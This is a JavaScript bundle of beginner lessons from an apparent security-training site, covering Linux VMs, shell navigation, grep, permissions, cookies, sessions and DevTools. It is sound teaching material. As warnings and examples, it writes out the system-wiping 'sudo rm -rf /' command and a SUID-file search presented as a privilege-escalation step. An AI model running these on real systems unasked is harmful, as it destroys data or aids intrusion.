import{a as t,o as r,w as o,t as a,n as s,d as e}from"./blocks-DxhuarFu.js";import"./i18n-D2J1CDvC.js";const n=[{id:"linux-vm",level:"linux",icon:"🖥️",color:"#ffd166",minutes:15,title:"Ubuntu in a virtual machine",summary:"Your own Linux to experiment with: safely sealed off in a VM, with a snapshot as the undo button.",body:`
<h2 id="why-vm">Why a virtual machine?</h2>
<p>A <strong>virtual machine (VM)</strong> is a computer that runs as a program on your real computer. A <strong>hypervisor</strong> (such as VirtualBox or UTM) gives it a slice of your memory, a few CPU cores and one big file as its "disk". Inside it you install a complete operating system, here <strong>Ubuntu Linux</strong>.</p>
<ul>
<li><strong>Safe:</strong> whatever you break inside the VM stays inside the VM. Your Windows or macOS never notices.</li>
<li><strong>Snapshots:</strong> freeze the current state and jump back to it with one click.</li>
<li><strong>Realistic:</strong> servers on the Internet almost always run Linux, and almost always virtualised. You practise exactly what runs for real.</li>
</ul>
${t("The VM is a sandbox in the garden: dig, build and knock everything over without harming the lawn around it. The snapshot is a photo of the sandbox that lets you magic everything back.")}

<h2 id="install">Install Ubuntu</h2>
<p>Pick your system. The guide adapts, and your choice then applies in every lesson.</p>
${r({win:`<p>You need <a href="https://www.virtualbox.org/wiki/Downloads" target="_blank" rel="noopener">VirtualBox</a> (free) and the <a href="https://ubuntu.com/download/desktop" target="_blank" rel="noopener">Ubuntu Desktop 24.04 LTS</a> image (an <code>.iso</code> file, about 6 GB).</p>
<ol><li>Install and start VirtualBox.</li><li><b>New</b> → name it "ubuntu", choose the ISO. Tick "Skip unattended installation" if you want to watch the installer yourself.</li><li>Memory <b>4096 MB</b>, <b>2 CPUs</b>, disk <b>25 GB</b>.</li><li>Start it and follow the Ubuntu installer (language, keyboard, "Install Ubuntu", create your user).</li></ol>`,mac:`<p>VirtualBox barely runs on Macs with an <b>Apple chip (M1–M4)</b>. Use <a href="https://mac.getutm.app/" target="_blank" rel="noopener">UTM</a> (free) and <a href="https://ubuntu.com/download/server/arm" target="_blank" rel="noopener">Ubuntu Server for ARM</a> (the file ends in <code>arm64.iso</code>).</p>
<ol><li>Install and open UTM → <b>Create a New Virtual Machine</b> → <b>Virtualize</b> → <b>Linux</b>.</li><li>Choose the ARM ISO, <b>4096 MB</b> RAM, <b>2 cores</b>, <b>25 GB</b> storage.</li><li>Start → "Try or Install Ubuntu Server" → follow the installer and tick "OpenSSH server".</li><li>After the reboot, eject the ISO in UTM (CD icon), or the installer starts again.</li></ol>
<p>Ubuntu Server has no graphical desktop, only the terminal. That is exactly what we want to learn. On an <b>older Intel Mac</b> the Windows route with VirtualBox works too.</p>`,linux:`<p>On Linux the easiest way is <b>GNOME Boxes</b>:</p>
<pre class="code"><span class="k">$</span> sudo apt install gnome-boxes    <span class="c"># Fedora: sudo dnf install gnome-boxes</span></pre>
<ol><li>Open Boxes → <b>+</b> → "Download an OS" → choose <b>Ubuntu 24.04 LTS</b>.</li><li>Set <b>4 GB</b> RAM and <b>25 GB</b> storage.</li><li>Start it and follow the Ubuntu installer.</li></ol>
<p>Pros often move on to <code>virt-manager</code> (KVM), which can do more.</p>`})}
${o(`VM will not start and says something like "VT-x/AMD-V is not available"? Then virtualisation is switched off in your PC's BIOS/UEFI. It is usually called "Intel Virtualization Technology" or "SVM Mode" there.`)}

<h2 id="checklist">Your checklist</h2>
<p>Tick off what you have done on your computer. Your progress is saved.</p>
${a("vm",["Hypervisor installed (VirtualBox, UTM or Boxes)","Ubuntu ISO downloaded","VM created with 4 GB RAM and 25 GB storage","Ubuntu installed and logged in",'Typed <code>uname -a</code> in the terminal – it says "Linux"'])}

<h2 id="first">First commands</h2>
<p>Open the terminal (Ubuntu Desktop: <kbd>Ctrl</kbd>+<kbd>Alt</kbd>+<kbd>T</kbd>, Server: you are already in it) and bring the system up to date:</p>
<pre class="code"><span class="k">$</span> sudo apt update      <span class="c"># fetch the list of available packages</span>
<span class="k">$</span> sudo apt upgrade     <span class="c"># update everything</span>
<span class="k">$</span> whoami               <span class="c"># who am I?</span>
<span class="k">$</span> ip -br addr          <span class="c"># which IP does the VM have?</span></pre>
${s('<code>sudo</code> means "do this as administrator". Ubuntu then asks for <em>your</em> password. You will not see any asterisks while typing – that is on purpose.')}
<p>Now take your first <strong>snapshot</strong> (VirtualBox: <em>Snapshots</em> → <em>Take</em>; UTM: right-click the VM). Call it "fresh install". From now on you are allowed to break everything.</p>
${a("vm-first",["Ran <code>sudo apt update && sudo apt upgrade</code>",'Took the snapshot "fresh install"'])}

${e("VM networking: NAT or bridge?",`
<p>By default the VM sits behind the hypervisor's <strong>NAT</strong>: it reaches the Internet but cannot be reached directly from your home network – just like your laptop behind the router (more on that later in the "Networking" path, lesson "NAT, firewalls &amp; security"). Ideal for a practice lab.</p>
<p>With a <strong>bridged adapter</strong> the VM gets its own IP from your home network and is visible to every device there. Handy for server tests, but more exposed. For deliberately vulnerable practice apps such as the Juice Shop, stay with NAT or "host-only".</p>`)}
${e("Alternatives: WSL, Multipass, the cloud",`
<p><strong>Windows</strong> ships an Ubuntu with <code>wsl --install</code> (PowerShell as administrator) that runs right next to Windows without a VM window. Great for practising the shell, but less isolated.</p>
<p><strong>Multipass</strong> (by Canonical) starts Ubuntu VMs with one command: <code>multipass launch --name lab</code>. And in the <strong>cloud</strong> (more on that later in the "Networking" path) you can rent a Linux VM for a few cents an hour.</p>`)}
`,checks:[{after:"why-vm",q:"What happens to your real computer if you accidentally delete important files inside the VM?",a:["Nothing, the VM is sealed off","The files are gone on the real computer too","The computer no longer boots"],c:0,why:"The VM has its own virtual disk. What happens inside stays inside."},{after:"install",q:"Which combination fits a Mac with an M2 chip?",a:["UTM with Ubuntu for ARM (arm64)","VirtualBox with Ubuntu for amd64","GNOME Boxes"],c:0,why:"Apple chips are ARM processors. UTM virtualises ARM systems quickly; an amd64 ISO would only be emulated, very slowly."},{after:"first",q:"What is a snapshot for?",a:["It saves a state of the VM you can return to","It takes a screenshot","It speeds up the VM"],c:0,why:"A snapshot is an undo point for the whole system."}],quiz:[{q:"What is the program that runs virtual machines called?",a:["Hypervisor","Compiler","Router","Kernel module"],c:0,why:"A hypervisor (VirtualBox, UTM, KVM, Hyper-V) shares the real hardware between VMs."},{q:"What does `sudo apt update` do?",a:["It installs all updates","It downloads the current package list but installs nothing yet","It reboots the machine","It deletes old packages"],c:1,why:"`update` only fetches the list. `apt upgrade` installs."},{q:'The VM says "VT-x/AMD-V is not available". What helps?',a:["Give it more RAM","Enable virtualisation in the BIOS/UEFI","Download a different ISO","Restart the Wi-Fi"],c:1,why:"Hardware virtualisation is disabled by default on many PCs and has to be enabled in the BIOS/UEFI."},{q:"Which network setting is safest for a deliberately vulnerable practice app?",a:["Bridged adapter","NAT or host-only","Directly on the Internet","Does not matter"],c:1,why:"Behind NAT/host-only the VM cannot be reached from your home network, so other devices cannot attack it."}]},{id:"linux-files",level:"linux",icon:"📂",color:"#ffd166",minutes:14,title:"Files & folders: cd, ls, find",summary:"How the Linux file system is laid out and how to move around, read, create and find files.",body:`
<h2 id="tree">One tree, one root</h2>
<p>Windows has drives (<code>C:\\</code>, <code>D:\\</code>). Linux has exactly <strong>one</strong> tree that starts at <code>/</code>, the "root". Everything hangs somewhere below it, even USB sticks and second disks.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Folder</th><th>What is in it</th></tr>
<tr><td><code>/home/ada</code></td><td>Your personal folder (short: <code>~</code>). You may do anything here.</td></tr>
<tr><td><code>/etc</code></td><td>System settings (text files!)</td></tr>
<tr><td><code>/var/log</code></td><td>Log files: what happened, who logged in?</td></tr>
<tr><td><code>/usr/bin</code></td><td>Programs such as <code>ls</code> and <code>grep</code></td></tr>
<tr><td><code>/tmp</code></td><td>Temporary files, emptied on reboot</td></tr>
<tr><td><code>/root</code></td><td>The administrator's home folder</td></tr>
</table></div>
${t("The file system is a building: <code>/</code> is the entrance, every folder a corridor with doors. <code>pwd</code> tells you which corridor you are in, <code>ls</code> shows the doors, <code>cd</code> walks through one.")}

<h2 id="paths">Paths: absolute and relative</h2>
<p>An <strong>absolute path</strong> starts with <code>/</code> and works from anywhere: <code>/home/ada/notes.txt</code>. A <strong>relative path</strong> starts from your current folder: standing in <code>/home/ada</code>, <code>notes.txt</code> is enough.</p>
<ul><li><code>.</code> = here, <code>..</code> = one level up</li><li><code>~</code> = your home folder</li><li><code>cd -</code> = back to the previous folder</li></ul>
<pre class="code"><span class="k">$</span> pwd                 <span class="c"># where am I?</span>
<span class="c">/home/ada</span>
<span class="k">$</span> cd projects/website <span class="c"># relative, going in</span>
<span class="k">$</span> cd ..               <span class="c"># one level up → /home/ada/projects</span>
<span class="k">$</span> cd /var/log         <span class="c"># absolute, from anywhere</span>
<span class="k">$</span> cd                  <span class="c"># no target: go home</span></pre>
${s("Press <kbd>Tab</kbd> to complete names. Pros almost never type a file name in full. It saves time and prevents typos.")}

<h2 id="look">Look, read, create</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Command</th><th>Does</th></tr>
<tr><td><code>ls</code>, <code>ls -l</code>, <code>ls -a</code></td><td>Show contents; <code>-l</code> with details, <code>-a</code> hidden files too (they start with a dot)</td></tr>
<tr><td><code>cat file</code></td><td>Print a whole file</td></tr>
<tr><td><code>less file</code></td><td>Read a long file page by page (<kbd>q</kbd> quits)</td></tr>
<tr><td><code>head -n 5 file</code> / <code>tail -n 5 file</code></td><td>First / last lines</td></tr>
<tr><td><code>mkdir folder</code>, <code>touch file</code></td><td>Create a folder or an empty file</td></tr>
<tr><td><code>cp a b</code>, <code>mv a b</code></td><td>Copy, move or rename</td></tr>
<tr><td><code>rm file</code>, <code>rm -r folder</code></td><td>Delete – no recycle bin!</td></tr>
</table></div>
${o("<code>rm</code> does not ask and has no recycle bin. And <code>sudo rm -rf /</code> wipes the whole system. Read every command with <code>rm</code> twice before pressing <kbd>Enter</kbd> – and be suspicious when someone online tells you to run one.")}

<h2 id="find">Finding files</h2>
<p><code>find</code> searches a folder and all its subfolders:</p>
<pre class="code"><span class="k">$</span> find ~ -name "*.txt"          <span class="c"># every .txt file in your home</span>
<span class="k">$</span> find /var/log -name "*.log"   <span class="c"># every log file</span>
<span class="k">$</span> find . -type d                <span class="c"># folders only, from here</span></pre>
<p>The asterisk <code>*</code> means "any characters". Put the pattern in quotes, or the shell replaces the <code>*</code> first.</p>

<h2 id="try">Try it</h2>
<p>This terminal simulates an Ubuntu with files. Solve the missions – on a phone they are below the terminal. <b>?</b> gives you a hint.</p>
<div data-widget="shell" data-set="nav"></div>

${e('"Everything is a file"',`
<p>On Linux, devices and system information are files too. <code>/dev/sda</code> is the first disk, <code>/proc/cpuinfo</code> describes the CPU, <code>/proc/&lt;pid&gt;/</code> holds information on every running process. That is why tools like <code>cat</code> and <code>grep</code> work for almost everything.</p>
<pre class="code"><span class="k">$</span> cat /proc/cpuinfo | head
<span class="k">$</span> ls /dev</pre>`)}
${e("Getting help: man and --help",`
<p>Almost every command explains itself: <code>ls --help</code> lists the options briefly, <code>man ls</code> opens the full manual (search with <kbd>/</kbd>, quit with <kbd>q</kbd>). <code>tldr ls</code> (after <code>sudo apt install tldr</code>) shows the most useful examples.</p>`)}
`,checks:[{after:"tree",q:"Where does Linux keep the system settings?",a:["/etc","/home","/tmp"],c:0,why:"/etc holds the configuration as text files, e.g. /etc/hosts."},{after:"paths",q:"You are in /home/ada/projects. Where does `cd ..` take you?",a:["/home/ada","/home","/"],c:0,why:".. is always exactly one level up."},{after:"look",q:"How do you also show hidden files like .bashrc?",a:["ls -a","ls -l","cat -a"],c:0,why:"Files starting with a dot are hidden. -a (all) shows them."},{after:"find",q:"Which command finds every .log file under /var?",a:['find /var -name "*.log"',"ls /var *.log","grep /var .log"],c:0,why:"find searches recursively; -name filters by a file name pattern."}],quiz:[{q:"What is the difference between `/var/log` and `var/log`?",a:["None","The first is absolute, the second relative to the current folder","The second is faster","The first needs sudo"],c:1,why:"A leading / means: from the root. Without it the path starts at the current folder."},{q:"What does `~` stand for?",a:["The root /","The current user's home folder","The previous folder","The recycle bin"],c:1,why:"~ is short for /home/&lt;your-name&gt;."},{q:"What happens after `rm important.txt`?",a:["The file is in the recycle bin","The file is gone, there is no recycle bin","Linux asks first","Nothing without sudo"],c:1,why:"rm deletes immediately. Hence: snapshots and backups!"},{q:"Which command shows only the last 20 lines of a log file?",a:["head -n 20 file","tail -n 20 file","cat -20 file","less 20 file"],c:1,why:"tail shows the end of a file; in logs that is where the newest entries are."}]},{id:"linux-grep",level:"linux",icon:"🔎",color:"#ffd166",minutes:14,title:"grep & pipes: searching text",summary:"Search log files, chain commands with | and find out in seconds who is attacking your server.",body:`
<h2 id="grep">grep: the terminal's search engine</h2>
<p><code>grep PATTERN file</code> prints every line that contains the pattern. It is the most important tool for finding things in log files and configuration.</p>
<pre class="code"><span class="k">$</span> grep ERROR app.log
<span class="c">ERROR database timeout</span>
<span class="c">ERROR database timeout</span></pre>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Option</th><th>Meaning</th></tr>
<tr><td><code>-i</code></td><td>Ignore upper/lower case</td></tr>
<tr><td><code>-n</code></td><td>Show line numbers</td></tr>
<tr><td><code>-c</code></td><td>Only count</td></tr>
<tr><td><code>-v</code></td><td>Invert: lines <em>without</em> the pattern</td></tr>
<tr><td><code>-r</code></td><td>Search a whole folder</td></tr>
</table></div>

<h2 id="regex">Patterns with regular expressions</h2>
<p>The pattern can be a <strong>regular expression</strong>, a small search language:</p>
<ul>
<li><code>^Failed</code> – the line <em>starts</em> with "Failed"</li>
<li><code>ssh2$</code> – the line <em>ends</em> with "ssh2"</li>
<li><code>.</code> – any one character, <code>.*</code> – any number of them</li>
<li><code>[0-9]+</code> – one or more digits (with <code>grep -E</code>)</li>
</ul>
<pre class="code"><span class="k">$</span> grep -E "from [0-9.]+ port 22" auth.log</pre>
${s("Quote patterns as soon as they contain spaces or special characters such as <code>*</code>.")}

<h2 id="pipes">Pipes: chaining commands</h2>
<p>Every command has an input (<em>stdin</em>) and an output (<em>stdout</em>). The <code>|</code> character (pipe) plugs the output of one into the input of the next. That is how you build a machine out of small tools:</p>
<pre class="code"><span class="k">$</span> grep Failed auth.log | wc -l          <span class="c"># how many failed attempts?</span>
<span class="k">$</span> cat app.log | grep -i error | sort | uniq -c</pre>
${t("Pipes are an assembly line: the first worker (grep) picks out the right parts, the second (sort) lines them up, the third (uniq -c) counts identical parts. Each can do only one thing – together they build a car.")}
<div class="tbl-wrap"><table class="tbl">
<tr><th>Tool</th><th>Does</th></tr>
<tr><td><code>wc -l</code></td><td>Count lines</td></tr>
<tr><td><code>sort</code> (<code>-n</code>, <code>-r</code>)</td><td>Sort (numerically, reversed)</td></tr>
<tr><td><code>uniq -c</code></td><td>Merge identical neighbouring lines and count them (sort first!)</td></tr>
<tr><td><code>cut -d " " -f 3</code></td><td>Take column 3, separated by spaces</td></tr>
<tr><td><code>head</code> / <code>tail</code></td><td>Only the first / last lines</td></tr>
</table></div>

<h2 id="redirect">Redirecting into files</h2>
<p><code>&gt;</code> writes the output to a file (overwrites!), <code>&gt;&gt;</code> appends:</p>
<pre class="code"><span class="k">$</span> grep ERROR app.log &gt; errors.txt     <span class="c"># write fresh</span>
<span class="k">$</span> date &gt;&gt; errors.txt                  <span class="c"># append at the end</span></pre>

<h2 id="attack">In practice: who is attacking your server?</h2>
<p>Every server on the Internet is constantly probed by bots guessing SSH passwords. The failed attempts end up in <code>/var/log/auth.log</code>. A line looks like this:</p>
<pre class="code"><span class="c">Dec  3 09:12:01 ubuntu sshd[812]: Failed password for root from 203.0.113.9 port 51022 ssh2</span></pre>
<p>The IP is word number 12 (the double space after "Dec" counts as an empty field). So:</p>
<pre class="code"><span class="k">$</span> sudo grep Failed /var/log/auth.log | cut -d " " -f 12 | sort | uniq -c | sort -rn
<span class="c">      5 203.0.113.9</span>
<span class="c">      2 198.51.100.4</span></pre>
<p>One line of commands and you see the top attackers. Admins and security analysts work exactly like this every day. Try it yourself:</p>
<div data-widget="shell" data-set="grep"></div>

${e("stderr and 2>&1",`
<p>Besides stdout every command has a second output for error messages: <strong>stderr</strong>. <code>&gt;</code> only redirects stdout, so errors still appear on screen, which is usually handy.</p>
<pre class="code"><span class="k">$</span> find / -name "*.conf" 2&gt;/dev/null     <span class="c"># throw away errors ("Permission denied")</span>
<span class="k">$</span> ./backup.sh &gt; log.txt 2&gt;&amp;1          <span class="c"># both into one file</span></pre>`)}
${e("awk and sed in 60 seconds",`
<p><code>awk</code> is a mini programming language for columns: <code>awk '{print $1}' access.log</code> prints the first column and copes with repeated spaces better than cut. <code>sed</code> replaces text: <code>sed 's/http:/https:/g' links.txt</code>. With grep, sort, uniq, cut, awk and sed you can analyse almost any log file.</p>`)}
`,checks:[{after:"grep",q:"Which option only counts the matches instead of showing them?",a:["grep -c","grep -v","grep -n"],c:0,why:"-c stands for count."},{after:"regex",q:'Which pattern finds lines that start with "Failed"?',a:["^Failed","Failed$","*Failed"],c:0,why:"^ means start of line, $ means end of line."},{after:"pipes",q:"Why is `sort` almost always placed before `uniq -c`?",a:["uniq only merges identical lines that are next to each other","sort makes it faster","otherwise uniq only works with numbers"],c:0,why:"Only after sorting do identical lines sit next to each other and get counted correctly."},{after:"redirect",q:"What happens to the old content with `echo hi > note.txt`?",a:["It is overwritten","hi is appended","You get an error"],c:0,why:"One > overwrites, two >> append."}],quiz:[{q:'What does `grep -v "^#" config.txt` do?',a:["Shows only comment lines","Shows every line that does not start with #","Deletes comments from the file","Counts comments"],c:1,why:'-v inverts the search, ^# means "starts with #". So you see only the real settings.'},{q:"What does the `|` character do?",a:["It separates two independent commands","It feeds the left command's output into the right one","It writes to a file","It runs commands in parallel in the background"],c:1,why:"The pipe connects one command's stdout to the next one's stdin."},{q:"Which pipeline shows the most frequent lines first?",a:["sort | uniq -c | sort -rn","uniq -c | sort","sort -rn | uniq","wc -l | sort"],c:0,why:"Sort, count identical lines, then sort numerically in descending order."},{q:"Why does `grep Failed /var/log/auth.log` usually need sudo on Ubuntu?",a:["grep is an admin command","auth.log is only readable by root and the adm group","Log files are encrypted","It never does"],c:1,why:"Login logs are sensitive and therefore protected. More on that in the next lesson about permissions."}]},{id:"linux-perms",level:"linux",icon:"🔐",color:"#ffd166",minutes:14,title:"Permissions, users & sudo",summary:"Understand rwx, use chmod safely and learn why you should not work as root all the time.",body:`
<h2 id="users">Users and groups</h2>
<p>Linux is a multi-user system. Every file belongs to a <strong>user</strong> and a <strong>group</strong>. The superuser is called <strong>root</strong> and may do anything. You are a normal user who can briefly borrow root rights with <code>sudo</code> if you are in the <code>sudo</code> group.</p>
<pre class="code"><span class="k">$</span> id
<span class="c">uid=1000(ada) gid=1000(ada) groups=1000(ada),27(sudo)</span></pre>

<h2 id="rwx">Reading rwx</h2>
<p><code>ls -l</code> shows ten characters in front of every file:</p>
<pre class="code"><span class="c">-rwxr-x---  1 ada  devs  512  backup.sh</span>
<span class="c"> └┬┘└┬┘└┬┘</span>
<span class="c">  │  │  └── everyone else (o): ---  nothing</span>
<span class="c">  │  └───── group devs (g):     r-x  read, execute</span>
<span class="c">  └──────── owner ada (u):      rwx  read, write, execute</span></pre>
<p>The first character is the type: <code>-</code> file, <code>d</code> folder. Then come three groups of three. <strong>r</strong> = read, <strong>w</strong> = write, <strong>x</strong> = execute. For folders, <strong>x</strong> means "allowed to enter".</p>
${t("Think of a flat: you (u) have all the keys. Your flatmates (g) may use the kitchen but not read your diary. Visitors (o) may only ring the bell.")}

<h2 id="chmod">chmod: changing permissions</h2>
<p>Two notations, same result:</p>
<pre class="code"><span class="k">$</span> chmod u+x backup.sh     <span class="c"># owner may execute</span>
<span class="k">$</span> chmod go-w notes.txt    <span class="c"># group and others may no longer write</span>
<span class="k">$</span> chmod 600 diary.txt     <span class="c"># only me: read + write</span>
<span class="k">$</span> chmod 755 script.sh     <span class="c"># me everything, others read + execute</span></pre>
<p>The numbers are sums: <strong>r = 4</strong>, <strong>w = 2</strong>, <strong>x = 1</strong>. So 7 = rwx, 6 = rw-, 5 = r-x, 4 = r--, 0 = ---. Three digits for u, g, o.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Number</th><th>Permissions</th><th>Typical for</th></tr>
<tr><td><code>644</code></td><td>rw-r--r--</td><td>normal files</td></tr>
<tr><td><code>600</code></td><td>rw-------</td><td>private files, SSH keys</td></tr>
<tr><td><code>755</code></td><td>rwxr-xr-x</td><td>scripts and folders</td></tr>
<tr><td><code>777</code></td><td>rwxrwxrwx</td><td>almost never – everyone may do everything!</td></tr>
</table></div>
${o('"Permission denied? Just <code>chmod 777</code>!" is one of the most dangerous pieces of advice online. It lets every process change the file – including an attacker who got into another service through a web vulnerability.')}

<h2 id="sudo">root and sudo</h2>
<p><code>sudo command</code> runs exactly <em>one</em> command as root. Afterwards you are you again. This follows the <strong>principle of least privilege</strong>: every process gets only as much power as it needs right now. Click a malicious link as root, or make a typo, and the whole system is affected at once.</p>
<pre class="code"><span class="k">$</span> apt install htop
<span class="c">E: Unable to acquire the dpkg frontend lock, are you root?</span>
<span class="k">$</span> sudo apt install htop   <span class="c"># asks for your password</span></pre>
${s("Every use of sudo is logged – in <code>/var/log/auth.log</code>. Admins can see who did what as root, and when.")}

<h2 id="try">Try it</h2>
<div data-widget="shell" data-set="perms"></div>

${e("SUID: when programs run as root",`
<p>Some programs briefly need root rights even when a normal user starts them, e.g. <code>passwd</code> (writes to /etc/shadow). That is what the <strong>SUID bit</strong> is for: <code>-rwsr-xr-x</code> (an <b>s</b> instead of <b>x</b>). If such a program has a bug, the attacker becomes root – a classic route to <em>privilege escalation</em>. That is why pentesters first look for SUID files with <code>find / -perm -4000 2&gt;/dev/null</code>.</p>`)}
${e("Who may use sudo? /etc/sudoers",`
<p>The rules live in <code>/etc/sudoers</code> (edit only with <code>sudo visudo</code>, which checks the syntax). A line like <code>%sudo ALL=(ALL:ALL) ALL</code> means: members of the sudo group may do anything. It can be narrowed down too, e.g. a user may only run <code>systemctl restart nginx</code>.</p>`)}
`,checks:[{after:"users",q:"What is the Linux user who may do anything called?",a:["root","admin","sudo"],c:0,why:"root has user ID 0. sudo is the command used to borrow its rights."},{after:"rwx",q:"What does r-x mean for the group?",a:["Read and execute, but not write","Write only","Nothing at all"],c:0,why:"r = read, - = no write, x = execute."},{after:"chmod",q:"What does `chmod 640 file` give?",a:["rw-r-----","rwxr-----","rw-rw-r--"],c:0,why:"6 = 4+2 = rw-, 4 = r--, 0 = ---."},{after:"sudo",q:"Why not work as root all the time?",a:["Mistakes and malware would immediately have full control of the system","root is slower","root has no Internet"],c:0,why:"Principle of least privilege: only as much power as needed right now."}],quiz:[{q:'A script will not start with `./run.sh`: "Permission denied". What is the right fix?',a:["sudo chmod 777 run.sh","chmod u+x run.sh","rm run.sh","sudo ./run.sh"],c:1,why:"Only your execute right is missing. 777 would give everyone everything, sudo would be far too much power."},{q:"Which permissions should a private SSH key have?",a:["777","755","644","600"],c:3,why:"Only you may read it. SSH even refuses to use a key that others can read."},{q:"What does x mean on a folder?",a:["You may enter it (cd)","You may delete it","It is hidden","It is a program"],c:0,why:"For folders, x controls entry and r controls listing the contents."},{q:"Where is it recorded who used sudo?",a:["Nowhere","/var/log/auth.log","/etc/hosts","~/.bashrc"],c:1,why:"sudo logs every call with user, folder and command."}]}],i=[{id:"web-sessions",level:"web",icon:"🍪",color:"#ff5c9a",minutes:14,title:"Cookies, sessions & login",summary:"How a website remembers that you are logged in – and how attackers exploit exactly that.",body:`
<h2 id="stateless">HTTP has no memory</h2>
<p>Every HTTP request stands on its own (see the lesson "HTTP &amp; TLS"). On the second request the server no longer knows you were just there. Yet your basket stays full and you stay logged in. How?</p>
${t("At the theatre you hand in your coat and get a token with the number 42. The cloakroom does not know you – but it knows 42. Whoever holds the token gets the coat.")}

<h2 id="cookies">Cookies</h2>
<p>A <strong>cookie</strong> is such a token. The server sends it with a response, the browser puts it in its cookie jar and automatically sends it along with <em>every</em> further request to that site:</p>
<pre class="code"><span class="k">← HTTP/1.1 200 OK</span>
Set-Cookie: session=8f3a91c2; HttpOnly; Secure; SameSite=Lax
<span class="k">→ GET /account HTTP/1.1</span>
Cookie: session=8f3a91c2</pre>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Attribute</th><th>Protects against</th></tr>
<tr><td><code>HttpOnly</code></td><td>JavaScript cannot read the cookie → XSS cannot steal it</td></tr>
<tr><td><code>Secure</code></td><td>Only sent over HTTPS → no eavesdropping on open Wi-Fi</td></tr>
<tr><td><code>SameSite=Lax</code></td><td>Not sent with requests from other sites → protects against CSRF</td></tr>
<tr><td><code>Max-Age</code> / <code>Expires</code></td><td>Lifetime; without it the cookie disappears when the browser closes</td></tr>
</table></div>

<h2 id="sessions">Sessions</h2>
<p>With a <strong>session</strong> the cookie only holds a long random number, the <em>session ID</em>. Everything that belongs to it (who you are, your basket) is stored on the server. So the ID is worth as much as your password: whoever has it <em>is</em> you as far as the server is concerned. That is called <strong>session hijacking</strong>.</p>
<p>Try it: log in, open your account, then let an injected script try to steal the cookie – once with and once without <code>HttpOnly</code>.</p>
<div data-widget="session"></div>

<h2 id="auth">Login done right</h2>
<p><strong>Authentication</strong> means "who are you?" (login). <strong>Authorisation</strong> means "what may you do?" (may you see order no. 1234?). <em>The server</em> must check both, on every request.</p>
<ul>
<li><strong>Never store passwords in plain text.</strong> Servers store only a slow, salted <em>hash</em> (bcrypt, Argon2). If the database is stolen, the passwords are not readable right away.</li>
<li><strong>Two-factor authentication (2FA/MFA):</strong> even with a stolen password the attacker lacks the code from your phone or the hardware key.</li>
<li><strong>Logout deletes the session on the server</strong>, not just the cookie in the browser.</li>
</ul>
${s("Many modern apps use <strong>tokens</strong> such as JWT (JSON Web Token) instead of session IDs. They carry the data themselves and are signed by the server. Same principle: whoever holds the token is logged in.")}

${e("CSRF: when another site clicks in your name",`
<p>Without SameSite the browser would also send your cookie when <em>evil.example</em> secretly submits a form to <em>bank.example/transfer</em>. The bank would see a genuine, logged-in request. That is <strong>cross-site request forgery</strong>. Protection: <code>SameSite</code> cookies plus a secret CSRF token in every form.</p>`)}
${e("Why password hashes must be slow",`
<p>A normal hash like SHA-256 is fast on purpose: a graphics card computes billions per second. An attacker with stolen hashes simply tries every dictionary password. bcrypt and Argon2 are deliberately slow and memory-hungry, so guessing takes years instead of minutes. The <strong>salt</strong> (a random value per user) makes identical passwords produce different hashes.</p>`)}
`,checks:[{after:"stateless",q:"Why does a website need cookies to keep you logged in?",a:["Because HTTP remembers nothing between two requests","Because TLS requires it","Because the browser would crash otherwise"],c:0,why:"HTTP is stateless. The cookie ties the separate requests to your session."},{after:"cookies",q:"Which attribute stops JavaScript from reading the cookie?",a:["HttpOnly","Secure","Max-Age"],c:0,why:"HttpOnly hides the cookie from document.cookie. Secure only makes sure it travels over HTTPS."},{after:"sessions",q:"An attacker has your session ID. What can they do?",a:["Pose as you without knowing your password","Only see your user name","Nothing, they also need the password"],c:0,why:"To the server, the session ID is the proof that you are logged in."},{after:"auth",q:"How should a server store passwords?",a:["As a slow, salted hash (e.g. Argon2)","Encrypted with a key","In plain text, but in a protected database"],c:0,why:"A hash cannot be reversed. Slow and salted makes it robust against brute-force guessing too."}],quiz:[{q:"What is the difference between authentication and authorisation?",a:["None","Authentication checks who you are; authorisation what you may do","Authorisation is login, authentication logout","The browser does authentication, the server authorisation"],c:1,why:'First "who?", then "may they do this?". The server checks both.'},{q:"Why should logging out delete the session on the server?",a:["So that a stolen copy of the cookie becomes worthless","So the browser gets faster","Because of cookie banners","It need not"],c:0,why:"If only the browser deletes the cookie, a stolen copy keeps working."},{q:"Which cookie attribute helps against CSRF?",a:["HttpOnly","SameSite","Path","Domain"],c:1,why:"SameSite stops the cookie from being sent with requests started by other sites."},{q:"What protects your account if your password appears in a data breach?",a:["A long password","Two-factor authentication","HttpOnly","Incognito mode"],c:1,why:"With 2FA the attacker lacks the second factor even though they know the password."}]},{id:"web-devtools",level:"web",icon:"🛠️",color:"#ff5c9a",minutes:12,title:"Browser developer tools",summary:"See every request, cookie and script of a website yourself – using PacketCraft as the example.",body:`
<h2 id="open">Opening the DevTools</h2>
<p>Every desktop browser has built-in <strong>developer tools</strong>. They show what a website really does: which requests it sends, what it stores and which errors occur. For security people this is the first tool, even before Burp.</p>
${r({win:'<p><b>Chrome, Edge, Firefox:</b> <kbd>F12</kbd> or <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd>. Right-click an element → "Inspect" jumps straight to its HTML.</p>',mac:'<p><b>Chrome, Edge, Firefox:</b> <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd>.</p><p><b>Safari:</b> first enable it under Safari → Settings → Advanced → "Show features for web developers". Then <kbd>⌘</kbd>+<kbd>⌥</kbd>+<kbd>I</kbd> too.</p>',linux:"<p><b>Chrome, Chromium, Firefox:</b> <kbd>F12</kbd> or <kbd>Ctrl</kbd>+<kbd>Shift</kbd>+<kbd>I</kbd>.</p>"})}
${s("Phones have no DevTools. Do this lesson on a computer – or read it now and try it later.")}

<h2 id="network">The Network tab</h2>
<p>Open the <strong>Network</strong> tab and reload the page. Every row is an HTTP request. Click one and you see:</p>
<ul>
<li><strong>Headers:</strong> method, URL, status code, all request and response headers (including <code>Cookie</code> and <code>Set-Cookie</code>).</li>
<li><strong>Response / Preview:</strong> what the server sent back.</li>
<li><strong>Timing:</strong> how long DNS, connecting, TLS and waiting took.</li>
</ul>
<p>Useful tick boxes: "Preserve log" (keep the log across page loads) and "Disable cache". Right-click → "Copy as cURL" copies a request as a terminal command.</p>
${t("The Network tab is your browser's outbox and inbox: every letter with sender, recipient, contents and delivery time.")}

